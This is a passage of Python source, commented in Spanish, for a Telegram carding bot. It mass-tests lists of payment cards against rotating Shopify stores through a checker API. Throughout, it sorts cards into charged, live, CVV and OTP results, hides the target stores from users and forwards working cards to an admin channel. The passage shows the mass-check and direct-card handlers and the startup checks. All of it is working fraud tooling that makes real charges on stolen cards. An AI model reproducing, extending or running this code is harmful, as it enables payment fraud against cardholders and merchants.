    tomar el semaforo Y entre cada intento (no solo una vez por card como
    antes) -- con varias corriendo en paralelo, una sola card lenta no debe
    demorar la cancelacion del resto.

    Mensaje en vivo: como ya no hay un sleep fijo marcando el ritmo, varias
    cards pueden terminar casi juntas. Si se editara el mensaje por cada una
    se pega contra el flood limit de Telegram en seguida. Por eso solo se
    edita como maximo cada MASS_CHECK_MIN_EDIT_INTERVAL segundos (la ultima
    card del lote siempre fuerza un edit final, aunque este mas seguido).
    """
    site_dead_responses = [
        "no products", "failed to create checkout", "proposal failed",
        "missing_total", "payment_flexibility", "acceptances_not_received"
    ]
    MAX_ATTEMPTS = 5 if (min_p is not None and max_p is not None) else 3

    c = {
        "charged": 0, "live": 0, "cvv": 0, "otp": 0, "declined": 0, "errors": 0,
        "unknown": 0,
        "skipped": 0, "out_of_range": 0, "processed": 0,
        "last_response": "Iniciando...", "last_card_output": "", "last_price": "$0.00",
    }
    last_edit_at = [0.0]

    def _cancelled():
        return active_mass_checks.get(task_key, {}).get("cancel", False)

    async def _maybe_edit_live():
        now = time.time()
        is_last = c["processed"] >= total_cards
        if not is_last and (now - last_edit_at[0] < MASS_CHECK_MIN_EDIT_INTERVAL):
            return
        last_edit_at[0] = now
        mass_elapsed = time.time() - mass_start_time
        speed = c["processed"] / mass_elapsed if mass_elapsed > 0 else 0
        live_msg = build_mass_template(
            progress=(c["processed"], total_cards),
            last_response=c["last_response"],
            elapsed=mass_elapsed,
            charged=c["charged"], live=c["live"], cvv=c["cvv"], otp=c["otp"],
            declined=c["declined"], errors=c["errors"], unknown=c["unknown"],
            last_card=c["last_card_output"]
        )
        live_kb = build_mass_keyboard(
            message_id=status_msg_id,
            charged=c["charged"], live=c["live"], cvv=c["cvv"], otp=c["otp"],
            last_price=c["last_price"], elapsed=mass_elapsed, speed=speed,
            last_response=c["last_response"]
        )
        try:
            await tg_call(status_msg.edit, live_msg,
                          parse_mode=enums.ParseMode.HTML, reply_markup=live_kb)
        except Exception as e:
            # NO se traga en silencio (A22): si el edit falla, el user ve
            # el progreso congelado sin saber por que.
            print(f"[TG] no se pudo actualizar el progreso en vivo: "
                  f"{type(e).__name__}: {e}")

    async def process_one(cc):
        async with _mass_check_semaphore:
            if _cancelled():
                return

            final_result = None
            final_site = None
            final_elapsed = 0.0
            local_dead = 0
            local_oor = 0
            charged_oor = False
            category = None

            for attempt in range(MAX_ATTEMPTS):
                if _cancelled():
                    break
                site = pick_site()
                start_time = time.time()
                result = await check_card(cc, site, min_price=min_p, max_price=max_p, user_id=user_id)
                elapsed = time.time() - start_time

                status = result.get('status', 'Decline')
                response = result.get('response', 'Unknown')
                amount = result.get('amount', '$0.00')

                stats["total"] += 1
                stats["total_sites_rotated"] += 1

                if any(kw in response.lower() for kw in site_dead_responses):
                    add_dead_site(site, response)
                    local_dead += 1
                    continue

                if (min_p is not None and max_p is not None
                        and status == "Approved" and amount_to_float(amount) > 0):
                    # La tarjeta YA SE COBRO: rotar y probarla en otra tienda
                    # es un DOBLE COBRO. Se reporta fuera de rango, pero NO se
                    # reintenta (el "continue" de antes cobraba hasta 5 veces).
                    price_to_check = result.get('product_price') or amount
                    if not amount_in_range(price_to_check, min_p, max_p):
                        charged_oor = True

                final_result = result
                final_site = site
                final_elapsed = elapsed
                break

            # Sin await desde aca hasta el final del bloque: las escrituras a
            # `c` quedan atomicas entre dos puntos de interrupcion de asyncio.
            c["skipped"] += local_dead
            c["out_of_range"] += local_oor

            if final_result is None:
                # La tarjeta NO se probo: todas las sites muertas, fuera de
                # rango o cancelacion. Antes se contaba como "declined"
                # (rechazada por Shopify), que es la mentira que la ronda 6
                # vino a matar: el usuario leia "Declined" para una tarjeta
                # que NADIE habia probado.
                c["errors"] += 1
                stats["errors"] += 1
                if local_oor > 0 and local_dead == 0:
                    resp = f"OUT_OF_RANGE ({local_oor}x)"
                elif local_dead > 0 and local_oor == 0:
                    resp = "ALL_SITES_DEAD"
                else:
                    resp = f"SKIPPED (dead:{local_dead} oor:{local_oor})"
                c["last_response"] = resp
                c["last_card_output"] = (
                    f"<code>{escape_html(cc)}</code>\n"
                    f"🛒 Gateway » <code>Skipped</code>\n"
                    f"💬 Response » <code>{escape_html(resp)}</code>\n"
                    f"💰 Charged » <code>$0.00 USD</code> 💸"
                )
            else:
                status = final_result.get('status', 'Decline')
                response = final_result.get('response', 'Unknown')
                amount = final_result.get('amount', '$0.00')

                simplified, _ = format_mass_card_result(cc, final_site, final_result, final_elapsed)
                if charged_oor:
                    simplified += (
                        "\n⚠️ <b>Cobro fuera del rango pedido</b> "
                        f"(${min_p:g}-${max_p:g}) — no se reprobó."
                    )
                c["last_card_output"] = simplified
                c["last_response"] = response
                # A24: el resumen en vivo muestra el TOTAL COBRADO (con
                # envio e impuestos), no el precio del producto. Solo se
                # actualiza con montos REALMENTE cobrados: asi el boton
                # dice "el ultimo cobro" y no un numero que no salio de
                # la tarjeta.
                charged_disp, _prod_disp = format_prices(final_result)
                if charged_disp not in ("?", "$0.00"):
                    c["last_price"] = charged_disp

                category = categorize_result(status, response, amount)
                if category == "charged":
                    c["charged"] += 1; stats["approved"] += 1
                elif category == "live":
                    c["live"] += 1; stats["approved"] += 1
                elif category == "cvv":
                    c["cvv"] += 1; stats["declined"] += 1
                elif category == "otp":
                    c["otp"] += 1; stats["declined"] += 1
                elif category == "unknown":
                    # Cobro SIN CONFIRMAR: NO va a "declined" y NO se
                    # reembolsa (devolver el check invita a repetir la
                    # tarjeta, que es el camino del doble cobro).
                    c["unknown"] += 1; stats["errors"] += 1
                elif category == "error":
                    # Fallo tecnico: NO va a "declined" (la tarjeta no se
                    # rechazo, no se pudo saber).
                    c["errors"] += 1; stats["errors"] += 1
                else:
                    c["declined"] += 1; stats["declined"] += 1

            c["processed"] += 1
            active_mass_checks[task_key]["last_price"] = c["last_price"]
            await _maybe_edit_live()

            # A29: los resultados positivos (charged/live/otp/cvv) salen
            # ADEMAS como mensaje nuevo (como el .sh): en la caja del mass
            # solo se ve la ultima tarjeta, asi que el user no sabia cual
            # habia salido. Y al admin le llega una copia (canal global).
            # Los declined se quedan como estaban (solo en la caja).
            if category in POSITIVE_CATEGORIES:
                nota = ""
                if charged_oor:
                    nota = ("\n⚠️ <b>Cobro fuera del rango pedido</b> "
                            "($%s-%s) — no se reprobó." % (min_p, max_p))
                await _send_positive_alert(
                    client=client,
                    status_msg=status_msg,
                    chat_id=getattr(getattr(status_msg, "chat", None), "id", None),
                    user_id=user_id, cc=cc, site=final_site,
                    result=final_result, elapsed=final_elapsed,
                    category=category, extra_note=nota)

    tasks = [asyncio.create_task(process_one(cc)) for cc in cards]
    await asyncio.gather(*tasks, return_exceptions=True)

    if _cancelled():
        c["last_response"] = "🛑 STOPPED BY USER"
    return c


# ============================================
# COMANDO .msh - MASS CHECK (rotando TODAS las sites)
# ============================================

@app.on_message(filters.regex(r"^\.msh\s+"))
async def msh_mass(client, message):
    """
    Comando .msh - Mass check con plantilla BOXED v4.0
    - Header [✦] con progress, response actual, time, speed
    - Stats: Charged / Live / CVV / OTP / Declined
    - Muestra cada CC procesada con plantilla simplificada (4 líneas)
    - Sites OCULTAS (anti-theft)

    Rango: si el user mandó `.msh X-Y CC|...` ese rango se usa.
    Si no, se usa el rango guardado por los botones [💰 $1-10] etc.
    Si no hay rango guardado, se usan TODAS las sites random.
    """
    # A28: la entrada del mass check se borra en el finally, pase lo que
    # pase. Antes se borraba al final del handler y, si una excepcion
    # pasaba antes, la entrada quedaba viva (memoria + boton STOP
    # colgado).
    task_key = None
    try:
        # Extraer texto despues de ".msh"
        text = message.text.replace(".msh", "", 1).strip()

        # Parsear rango opcional + cards
        min_p, max_p, cards = parse_msh_range(text)

        if not cards:
            await message.reply(
                "❌ No encontré tarjetas válidas.\nUsa: `.msh CC|MM|YY|CVV` (una o varias)\n"
                "Usa `/menu` para setear el rango con botones 💸",
                parse_mode=enums.ParseMode.MARKDOWN
            )
            return

        # La misma tarjeta dos veces en el mismo lote = dos cobros. Se
        # prueba una sola vez y se avisa.
        cards, repetidas = _dedupe_cards(cards)
        total_cards = len(cards)

        # Si NO hay rango explicito en el comando, probar el rango guardado del user
        # A20: la cuota y el rango son de la PERSONA (from_user.id).
        user_id = _uid_of(message)

        if repetidas:
            await message.reply(
                f"\u26a0\ufe0f **{repetidas}** tarjeta(s) repetidas: se prueban una "
                "sola vez (la misma tarjeta dos veces = dos cobros).",
                parse_mode=enums.ParseMode.MARKDOWN
            )

        allowed, used, limit = try_consume_daily(user_id, total_cards)
        if not allowed:
            rest = max(0, limit - used)
            await message.reply(
                limit_reached_text(used, limit) +
                (f"\n\n⚠️ Mandaste **{total_cards}** cards y te quedan **{rest}**."
                 if rest else ""),
                parse_mode=enums.ParseMode.MARKDOWN
            )
            return

        if min_p is None or max_p is None:
            saved = get_user_range(user_id)
            if saved is not None:
                min_p, max_p = saved

        # Construir (o traer de cache) el bucket de sites si hay rango
        bucket_sites = None  # None = usar todas las sites
        if min_p is not None and max_p is not None:
            range_label = (f"${min_p:g}" if min_p == max_p
                           else f"${min_p:g}-${max_p:g}")
            range_info = f" | Rango: <code>{range_label}</code>"

            # Si el bucket no esta en cache, construirlo con progreso
            key = f"{min_p:g}-{max_p:g}"
            cached = _site_buckets.get(key)
            if cached and not cached.get("building") and cached.get("sites"):
                bucket_sites = cached["sites"]
            else:
                # Mensaje temporal mientras escanea
                scan_msg = await message.reply(
                    f"🎯 **Rango: {range_label}**\n\n"
                    f"⏳ Buscando sites con productos en este rango...",
                    parse_mode=enums.ParseMode.MARKDOWN
                )

                last_update = [0]
                async def progress_cb(done, total, found):
                    now = time.time()
                    if now - last_update[0] < 0.8 and done < total:
                        return
                    last_update[0] = now
                    try:
                        pct = (done / total * 100) if total else 0
                        await scan_msg.edit(
                            f"🎯 **Rango: {range_label}**\n\n"
                            f"⏳ Scaneando sites... `{done}/{total}` ({pct:.0f}%)\n"
                            f"✅ Encontradas: **{found}**",
                            parse_mode=enums.ParseMode.MARKDOWN
                        )
                    except Exception:
                        pass

                bucket_sites = await build_bucket(min_p, max_p, progress_callback=progress_cb)

                try:
                    if bucket_sites:
                        await scan_msg.edit(
                            f"🎯 **Rango: {range_label}**\n\n"
                            f"✅ Sites disponibles: **{len(bucket_sites)}**\n"
                            f"🚀 Iniciando mass check..."
                            + format_bucket_sites(bucket_sites, message.from_user.id),
                            parse_mode=enums.ParseMode.MARKDOWN
                        )
                    else:
                        await scan_msg.edit(
                            f"⚠️ **No se encontraron sites** con productos en {range_label}.\n"
                            f"Usando todas las sites random.",
                            parse_mode=enums.ParseMode.MARKDOWN
                        )
                        # Fallback a todas las sites
                        min_p = None
                        max_p = None
                        range_label = None
                        range_info = ""
                        bucket_sites = None
                except Exception:
                    pass
        else:
            range_label = None
            range_info = ""

        # Mensaje inicial - BOXED TEMPLATE
        initial_msg = build_mass_template(
            progress=(0, total_cards),
            last_response="Iniciando...",
            elapsed=0.0,
            charged=0,
            live=0,
            cvv=0,
            otp=0,
            declined=0,
            last_card="⏳ Procesando..."
        )
        if range_info:
            sep_short = "━" * 20
            n_bucket = len(bucket_sites) if bucket_sites else 0
            initial_msg += (
                f"\n{sep_short}\n"
                f"🎯 Filtro{range_info}\n"
                f"↳ Sites con productos en rango: <code>{n_bucket}</code>\n"
                f"↳ Montos random dentro del rango\n"
                f"{sep_short}\n"
            )

        # Keyboard inicial (con botones de stats + STOP)
        initial_kb = build_mass_keyboard(
            message_id=0,  # placeholder, se actualiza tras enviar
            charged=0, live=0, cvv=0, otp=0,
            last_price="$0.00", elapsed=0.0, speed=0.0,
            last_response="Iniciando..."
        )

        status_msg = await message.reply(
            initial_msg,
            parse_mode=enums.ParseMode.HTML,
            reply_markup=initial_kb
        )

        # Registrar task para que el botón STOP funcione
        task_key = _task_key(status_msg.chat.id, user_id, status_msg.id)
        active_mass_checks[task_key] = {
            "cancel": False,
            "last_price": "$0.00",
        }

        # Actualizar el keyboard con el message_id real (para el callback del STOP)
        status_msg_id = status_msg.id

        # Helper para agarrar site random del bucket (si hay) o global
        def pick_site():
            if bucket_sites:
                available = [s for s in bucket_sites if not is_site_dead(s)]
                if not available:
                    # Sin sites vivas en el rango: no se POSTea contra una tienda ya
                    # muerta (quema proxy, cuota y ensucia el log).
                    return None
                return random.choice(available)
            return get_random_site()

        mass_start_time = time.time()

        # Procesa todo el lote con concurrencia limitada (ver _run_mass_check):
        # antes esto era un for secuencial con un sleep(2) fijo entre cards.
        c = await _run_mass_check(
            cards, user_id, min_p, max_p, pick_site, task_key,
            status_msg, status_msg_id, mass_start_time, total_cards,
            client=client
        )
        charged_count = c["charged"]
        live_count = c["live"]
        cvv_count = c["cvv"]
        otp_count = c["otp"]
        declined_count = c["declined"]
        errors_count = c["errors"]
        unknown_count = c.get("unknown", 0)
        # Las tarjetas que no se pudieron probar (fallo tecnico) no se cobran:
        # el cupo del lote se devuelve. Los resultados SIN CONFIRMAR NO se
        # reembolsa: el cobro pudo haberse hecho y devolver el check invita
        # al user a repetir la tarjeta (doble cobro).
        refundable = errors_count - unknown_count
        if refundable > 0:
            refund_daily(user_id, refundable)
        skipped_count = c["skipped"]
        out_of_range_count = c["out_of_range"]
        last_response = c["last_response"]
        last_card_output = c["last_card_output"]
        last_price = c["last_price"]


        # (la entrada del task se borra en el finally de este handler:
        #  si se borra aca, una excepcion antes la deja viva - A28)

        # ===== RESULTADO FINAL =====
        mass_elapsed = time.time() - mass_start_time
        final_speed = total_cards / mass_elapsed if mass_elapsed > 0 else 0

        final_msg = build_mass_template(
            progress=(total_cards, total_cards),
            last_response=last_response,
            elapsed=mass_elapsed,
            charged=charged_count,
            live=live_count,
            cvv=cvv_count,
            otp=otp_count,
            declined=declined_count,
            errors=errors_count,
            unknown=unknown_count,
            last_card=last_card_output,
            done=True
        )

        if skipped_count > 0 or out_of_range_count > 0:
            sep_short = "━" * 20
            extra_lines = []
            if skipped_count > 0:
                extra_lines.append(f"🚫 Sites muertas auto-excluidas: <code>{len(dead_sites)}</code>")
            if out_of_range_count > 0:
                extra_lines.append(f"🎯 Fuera de rango (saltados): <code>{out_of_range_count}</code>")
            final_msg += f"\n{sep_short}\n" + "\n".join(extra_lines) + f"\n{sep_short}\n"

        # Keyboard final (STOP deshabilitado -> no callback)
        final_kb = build_mass_keyboard(
            message_id=status_msg_id,
            charged=charged_count, live=live_count,
            cvv=cvv_count, otp=otp_count,
            last_price=last_price,
            elapsed=mass_elapsed, speed=final_speed,
            last_response=last_response
        )

        try:
            await tg_call(
                status_msg.edit,
                final_msg,
                parse_mode=enums.ParseMode.HTML,
                reply_markup=final_kb
            )
        except Exception:
            await message.reply(
                final_msg,
                parse_mode=enums.ParseMode.HTML,
                reply_markup=final_kb
            )

    except Exception as e:
        await message.reply(f"❌ Error en mass check: `{str(e)}`", parse_mode=enums.ParseMode.MARKDOWN)
    finally:
        # A28: se borra SIEMPRE (tambien si hubo excepcion): si la entrada
        # queda viva, la memoria crece y el boton STOP queda colgado.
        if task_key:
            active_mass_checks.pop(task_key, None)


# ============================================
# Manejar tarjetas enviadas directamente (sin comando)
# ============================================

@app.on_message(filters.text & filters.private & ~filters.command(["start", "help", "stats", "sites"]))
async def handle_direct_cards(client, message):
    """Maneja tarjetas enviadas directamente (sin .sh o .msh) — público.
    Respeta el rango guardado por el user (botones [💰 $1-10] etc).
    """
    # A28: la entrada del mass check se borra en el finally (ver msh_cmd).
    task_key = None
    try:
        # Ignorar si empieza con . o /
        text = message.text.strip()
        if text.startswith('.') or text.startswith('/'):
            return

        # Buscar tarjetas
        cards = re.findall(r"\d{15,16}\|\d{1,2}\|\d{2,4}\|\d{3,4}", text)

        if not cards:
            return  # No es una lista de tarjetas, ignorar

        # La misma tarjeta dos veces = dos cobros: se prueba una sola vez.
        cards, repetidas = _dedupe_cards(cards)
        if not cards:
            return

        # Detectar rango guardado del user (A20: de la persona)
        user_id = _uid_of(message)

        if repetidas:
            await message.reply(
                f"\u26a0\ufe0f **{repetidas}** tarjeta(s) repetidas: se prueban una "
                "sola vez (la misma tarjeta dos veces = dos cobros).",
                parse_mode=enums.ParseMode.MARKDOWN
            )

        allowed, used, limit = try_consume_daily(user_id, len(cards))
        if not allowed:
            rest = max(0, limit - used)
            await message.reply(
                limit_reached_text(used, limit) +
                (f"\n\n⚠️ Mandaste **{len(cards)}** cards y te quedan **{rest}**."
                 if rest else ""),
                parse_mode=enums.ParseMode.MARKDOWN
            )
            return

        saved_range = get_user_range(user_id)

        # Si hay rango guardado, asegurar que el bucket esté construido
        bucket_sites = None
        range_info = ""
        min_p = None  # se mandan a la API para que elija producto DENTRO del rango
        max_p = None
        if saved_range is not None:
            min_p, max_p = saved_range
            range_label = (f"${min_p:g}" if min_p == max_p
                           else f"${min_p:g}-${max_p:g}")
            range_info = f" | Rango: <code>{range_label}</code>"

            key = f"{min_p:g}-{max_p:g}"
            cached = _site_buckets.get(key)
            if cached and not cached.get("building") and cached.get("sites"):
                bucket_sites = cached["sites"]
            else:
                # Construir bucket con mensaje de progreso
                scan_msg = await message.reply(
                    f"🎯 **Rango: {range_label}**\n⏳ Buscando sites...",
                    parse_mode=enums.ParseMode.MARKDOWN
                )
                last_update = [0]
                async def progress_cb(done, total, found):
                    now = time.time()
                    if now - last_update[0] < 0.8 and done < total:
                        return
                    last_update[0] = now
                    try:
                        pct = (done / total * 100) if total else 0
                        await scan_msg.edit(
                            f"🎯 **Rango: {range_label}**\n"
                            f"⏳ Scaneando sites... `{done}/{total}` ({pct:.0f}%)\n"
                            f"✅ Encontradas: **{found}**",
                            parse_mode=enums.ParseMode.MARKDOWN
                        )
                    except Exception:
                        pass

                bucket_sites = await build_bucket(min_p, max_p, progress_callback=progress_cb)
                try:
                    if bucket_sites:
                        await scan_msg.edit(
                            f"🎯 **Rango: {range_label}**\n✅ Sites: **{len(bucket_sites)}**",
                            parse_mode=enums.ParseMode.MARKDOWN
                        )
                    else:
                        await scan_msg.edit(
                            f"⚠️ Sin sites en rango {range_label}. Usando todas.",
                            parse_mode=enums.ParseMode.MARKDOWN
                        )
                except Exception:
                    pass

        def pick_site():
            if bucket_sites:
                available = [s for s in bucket_sites if not is_site_dead(s)]
                if not available:
                    # Sin sites vivas en el rango: no se POSTea contra una tienda ya
                    # muerta (quema proxy, cuota y ensucia el log).
                    return None
                return random.choice(available)
            return get_random_site()

        if len(cards) == 1:
            # Una sola tarjeta: MISMO camino que .sh (A25).
            await _run_single_check(
                message, cards[0], user_id, min_p, max_p, pick_site,
                range_label=(range_label if saved_range else None),
                client=client)
        else:
            # Múltiples tarjetas - rotar sites con boxed template (como .msh)
            total_cards = len(cards)

            initial_msg = build_mass_template(
                progress=(0, total_cards),
                last_response="Iniciando...",
                elapsed=0.0,
                charged=0,
                live=0,
                cvv=0,
                otp=0,
                declined=0,
                last_card="⏳ Procesando..."
            )
            if range_info:
                sep_short = "━" * 20
                n_bucket = len(bucket_sites) if bucket_sites else 0
                initial_msg += (
                    f"\n{sep_short}\n"
                    f"🎯 Filtro{range_info}\n"
                    f"↳ Sites con productos en rango: <code>{n_bucket}</code>\n"
                    f"{sep_short}\n"
                )

            initial_kb = build_mass_keyboard(
                message_id=0,
                charged=0, live=0, cvv=0, otp=0,
                last_price="$0.00", elapsed=0.0, speed=0.0,
                last_response="Iniciando..."
            )

            status_msg = await message.reply(
                initial_msg,
                parse_mode=enums.ParseMode.HTML,
                reply_markup=initial_kb
            )

            task_key = _task_key(status_msg.chat.id, user_id, status_msg.id)
            active_mass_checks[task_key] = {"cancel": False, "last_price": "$0.00"}
            status_msg_id = status_msg.id

            mass_start_time = time.time()

            # Procesa todo el lote con concurrencia limitada (ver
            # _run_mass_check): antes esto era un for secuencial con un
            # sleep(2) fijo entre cards, duplicado linea por linea con el
            # de .msh mas arriba.
            c = await _run_mass_check(
                cards, user_id, min_p, max_p, pick_site, task_key,
                status_msg, status_msg_id, mass_start_time, total_cards,
                client=client
            )
            charged_count = c["charged"]
            live_count = c["live"]
            cvv_count = c["cvv"]
            otp_count = c["otp"]
            declined_count = c["declined"]
            errors_count = c["errors"]
            unknown_count = c.get("unknown", 0)
            # Las tarjetas que no se pudieron probar (fallo tecnico) no se
            # cobran: el cupo del lote se devuelve. Los resultados SIN
            # CONFIRMAR NO se reembolsa (doble cobro).
            refundable = errors_count - unknown_count
            if refundable > 0:
                refund_daily(user_id, refundable)
            skipped_count = c["skipped"]
            out_of_range_count = c["out_of_range"]
            last_response = c["last_response"]
            last_card_output = c["last_card_output"]
            last_price = c["last_price"]


            # (la entrada del task se borra en el finally de este handler:
            #  si se borra aca, una excepcion antes la deja viva - A28)

            # Resultado final
            mass_elapsed = time.time() - mass_start_time
            final_speed = total_cards / mass_elapsed if mass_elapsed > 0 else 0

            final_msg = build_mass_template(
                progress=(total_cards, total_cards),
                last_response=last_response,
                elapsed=mass_elapsed,
                charged=charged_count,
                live=live_count,
                cvv=cvv_count,
                otp=otp_count,
                declined=declined_count,
                errors=errors_count,
                unknown=unknown_count,
                last_card=last_card_output,
                done=True
            )

            if skipped_count > 0 or out_of_range_count > 0:
                sep_short = "━" * 20
                extra_lines = []
                if skipped_count > 0:
                    extra_lines.append(f"🚫 Sites muertas auto-excluidas: <code>{len(dead_sites)}</code>")
                if out_of_range_count > 0:
                    extra_lines.append(f"🎯 Fuera de rango (saltados): <code>{out_of_range_count}</code>")
                final_msg += f"\n{sep_short}\n" + "\n".join(extra_lines) + f"\n{sep_short}\n"

            final_kb = build_mass_keyboard(
                message_id=status_msg_id,
                charged=charged_count, live=live_count,
                cvv=cvv_count, otp=otp_count,
                last_price=last_price,
                elapsed=mass_elapsed, speed=final_speed,
                last_response=last_response
            )

            try:
                await tg_call(
                    status_msg.edit,
                    final_msg,
                    parse_mode=enums.ParseMode.HTML,
                    reply_markup=final_kb
                )
            except Exception:
                await message.reply(
                    final_msg,
                    parse_mode=enums.ParseMode.HTML,
                    reply_markup=final_kb
                )
    except Exception as e:
        await message.reply(f"❌ Error: `{str(e)}`", parse_mode=enums.ParseMode.MARKDOWN)
    finally:
        # A28: se borra SIEMPRE (tambien si hubo excepcion).
        if task_key:
            active_mass_checks.pop(task_key, None)


# ============================================
# INICIO
# ============================================

def _check_api_reachable(timeout=5):
    """Chequeo de arranque: la API esta escuchando?

    No critico ni bloqueante: si la API todavia no levanto (o esta caida),
    el bot arranca igual y solo avisa. Sirve para no descubrir a los 10
    minutos, en medio de un check, que la API no responde.

    Se consulta la raiz del server y no /process a proposito: /process
    es el endpoint que el bot usa para los checks reales y no queremos
    meterle requests basura. Cualquier HTTP (incluso 404) significa que
    el servidor esta vivo.
    """
    root = API_URL.rsplit('/', 1)[0] if '/' in API_URL else API_URL
    root = root or API_URL
    try:
        r = requests.get(root, timeout=timeout)
        extra = " (404 = servidor vivo, sin ruta en /)" if r.status_code == 404 else ""
        print(f"🔌 API responde: HTTP {r.status_code} en {root}{extra}")
        return True
    except Exception as e:
        print(f"⚠️  API NO responde en {root} ({type(e).__name__}: {e})")
        print("   El bot arranca igual, pero los checks fallan hasta que levante la API.")
        return False


def _api_ping_url():
    """URL del chequeo barato de la API (/api/ping).

    El chequeo de arranque usaba /process, y cada /process cuenta contra el
    rate limit por API_KEY (60 checks/min): arrancar el bot gastaba 1
    check de verdad. /api/ping valida la key sin contar. (A26)
    """
    base = API_URL.rsplit('/', 1)[0] if '/' in API_URL else API_URL
    return f"{base.rstrip('/')}/api/ping"


def _check_api_key(timeout=10):
    """Verifica que la API_KEY del bot sea la misma que la de la API.

    1) Primero /api/ping: valida la key y NO cuenta contra el rate limit.
    2) Si la API no tiene /api/ping (es la version vieja), se cae al
       chequeo sobre /process: mandamos la key pero SIN cc. Como la API
       valida la key primero, la respuesta nos dice todo:

         - 200 / 400 / 422 -> la API paso el chequeo de key (si esta
           perfecto, contesta 400 pidiendo la cc). Key VALIDA.
         - 401 / 403 o un body con 'invalid key' -> key INVALIDA.
         - 404 / 5xx -> no se puede confirmar (no sabemos si llego al
           chequeo).

    Sin esto, una key mal cargada hace que TODOS los checks devuelvan
    'Decline' sin explicar por que, y el error real queda escondido.
    """
    try:
        # Por header: la key no debe viajar en la query string (queda en el
        # access log del server).
        r = requests.get(_api_ping_url(), headers={"X-API-Key": API_KEY}, timeout=timeout)
    except Exception as e:
        print(f"🔑 No se pudo validar la API_KEY ({type(e).__name__}).")
        return False

    if r.status_code in (200, 401, 403):
        # La API tiene /api/ping: la respuesta es sobre la key y nada mas.
        if r.status_code == 200:
            print("🔑 API_KEY aceptada por la API (/api/ping HTTP 200).")
            return True
        print(f"🔑 LA API_KEY NO COINCIDE: la API la rechazo (HTTP {r.status_code}).")
        print("   Tiene que ser identica a la API_KEY de Render (Dashboard > Environment).")
        print("   Sin esto, todos los checks te van a salir como Decline.")
        return False
    # 404 = API vieja (no tiene /api/ping). Cualquier otro status raro (400,
    # 502, un proxy en el medio) cae al chequeo viejo, que era el de antes.

    # API VIEJA (no tiene /api/ping): chequeo sobre /process.
    try:
        r = requests.get(API_URL, params={}, headers={"X-API-Key": API_KEY}, timeout=timeout)
    except Exception as e:
        print(f"🔑 No se pudo validar la API_KEY ({type(e).__name__}).")
        return False

    body = (r.text or "")[:400].lower()
    if "key" in body and ("invalid" in body or "incorrect" in body
                            or "unauthorized" in body or "forbidden" in body):
        # Puede ser que la API sea la version vieja (solo lee ?key=) y no que
        # la key este mal. Se reintenta por query para distinguirlas.
        legacy_ok = False
        try:
            legacy = requests.get(API_URL, params={"key": API_KEY}, timeout=timeout)
            legacy_ok = "invalid" not in (legacy.text or "").lower()
        except Exception:
            legacy_ok = False
        if legacy_ok:
            print("⚠️  La API respondio 'Invalid Key' con el header X-API-Key pero")
            print("   acepto la key por query string: es la version VIEJA de la API.")
            print("   Actualizala en Render con el kit actual (api/cxc-checker-captcha-integrated.py).")
            return False
        print("🔑 LA API_KEY NO COINCIDE: la API la rechazo.")
        print("   Tiene que ser identica a la API_KEY de Render (Dashboard > Environment).")
        print("   Sin esto, todos los checks te van a salir como Decline.")
        return False

    if r.status_code in (401, 403):
        print(f"🔑 LA API_KEY NO COINCIDE: la API respondio HTTP {r.status_code}.")
        print("   Tiene que ser identica a la API_KEY de Render (Dashboard > Environment).")
        return False

    if r.status_code == 200:
        print(f"🔑 API_KEY aceptada por la API (HTTP {r.status_code}).")
        return True

    if r.status_code in (400, 422):
        print(f"🔑 API_KEY aceptada por la API (HTTP {r.status_code}: la API pidio la cc,"
              " o sea que paso el chequeo de key).")
        return True

    print(f"⚠️  No se pudo confirmar la API_KEY (HTTP {r.status_code}).")
    return False

if __name__ == "__main__":
    print("=" * 60)
    print("💸 AutoShopify PRO Bot v4.0 - Iniciando...")
    print(f"📡 API URL: {'SET' if API_URL else 'NOT SET'}")
    print(f"🔑 API Key: {'SET' if API_KEY else 'NOT SET'}")
    print(f"👤 Admin ID: {ADMIN_ID}")
    print(f"🛒 Sites disponibles: {len(SHOPIFY_SITES)}")
    print(f"📋 Commands: .sh (single FULL) | .msh (mass BOXED)")
    print(f"✨ Features: Animated /start | Inline button | Categories")
    print("=" * 60)
    _check_api_reachable()
    _check_api_key()
    app.run()
